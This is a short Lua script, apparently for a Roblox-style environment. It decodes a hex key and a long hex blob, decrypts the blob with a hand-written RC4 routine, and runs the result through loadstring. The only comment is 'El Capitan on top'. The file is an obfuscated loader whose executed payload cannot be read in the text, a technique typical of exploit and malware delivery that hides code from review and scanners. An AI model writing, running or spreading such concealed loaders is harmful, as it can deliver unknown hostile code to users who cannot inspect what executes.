--[[ ⚓ El Capitan on top ]]
local k="f42c77167f7716064209e7bec5bad273ba889b1b7b1c2980907179638657256f"
local d="d02433dac25a5229659c9ab16658f080c36900f4ca890d127cab051de016441658f006a8509e6e6edd007a151c208c780ff4fef704b2493dfe46af5043de45ca1a4d69b3372dc90f1695501aa89e601fd1dbf81030c6b6e4f537f8512ec8dcac388cd3bf51e26b8c4bb6a2e1e04d8a11c89c3aeec36490159d562935429e2054d1e47e0be5dc42a3961eaa565be12e2acb649d051a75f3078a195a0cca0a7cfcda8539c065881c38d6fc3b824abf2f18342bea362864e061e94aa5150b3fb1fda28ddfa2c2fd55690e0bb1829de0f0dfbbaed06a8bef61739e4d2cecac6406e39e31fce8a434bb4c6409b8daad5757e627ec9b229dbd55d9c4f04b077a7931519d5e297bc47d7dc464be488dcd216b3a4b6f86b22bdb5b5905c83a53b00e4c36e786"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
